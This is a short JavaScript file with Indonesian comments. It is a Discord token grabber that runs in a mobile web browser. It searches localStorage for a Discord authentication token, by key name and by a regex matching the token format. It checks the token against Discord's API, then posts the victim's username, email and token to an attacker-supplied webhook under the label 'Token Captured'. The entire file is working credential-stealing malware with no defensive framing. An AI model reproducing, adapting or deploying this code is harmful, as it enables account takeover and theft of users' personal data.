(async () => {
    // Ngambil webhook dari parameter URL yang dikirim pas eksekusi
    const urlParams = new URLSearchParams(window.location.search);
    const WEBHOOK_URL = urlParams.get('w');

    if (!WEBHOOK_URL) {
        console.log("No webhook provided.");
        return;
    }

    let token = null;
    
    // 1. Scan localStorage
    for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        if (key === "token" || key.startsWith("token_")) {
            token = localStorage.getItem(key);
            break;
        }
    }

    // 2. Fallback regex
    if (!token) {
        for (let i = 0; i < localStorage.length; i++) {
            const val = localStorage.getItem(localStorage.key(i));
            if (typeof val === "string") {
                const match = val.match(/[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}/);
                if (match) {
                    token = match[0];
                    break;
                }
            }
        }
    }

    // 3. Kirim
    if (token) {
        try {
            const userRes = await fetch("https://discord.com/api/v10/users/@me", {
                headers: { "Authorization": token }
            });
            const user = await userRes.json();
            
            if (user.id) {
                await fetch(WEBHOOK_URL, {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({
                        username: "Mobile Web Grabber",
                        embeds: [{
                            title: "📱 Token Captured (Mobile Web)",
                            color: 65280,
                            fields: [
                                { name: "Username", value: `${user.username}#${user.discriminator}`, inline: true },
                                { name: "Email", value: user.email || "N/A", inline: true },
                                { name: "Token", value: `\`${token}\``, inline: false }
                            ]
                        }]
                    })
                });
                console.log("✅ Sent.");
            }
        } catch (e) {
            console.error("Err:", e);
        }
    }
})();
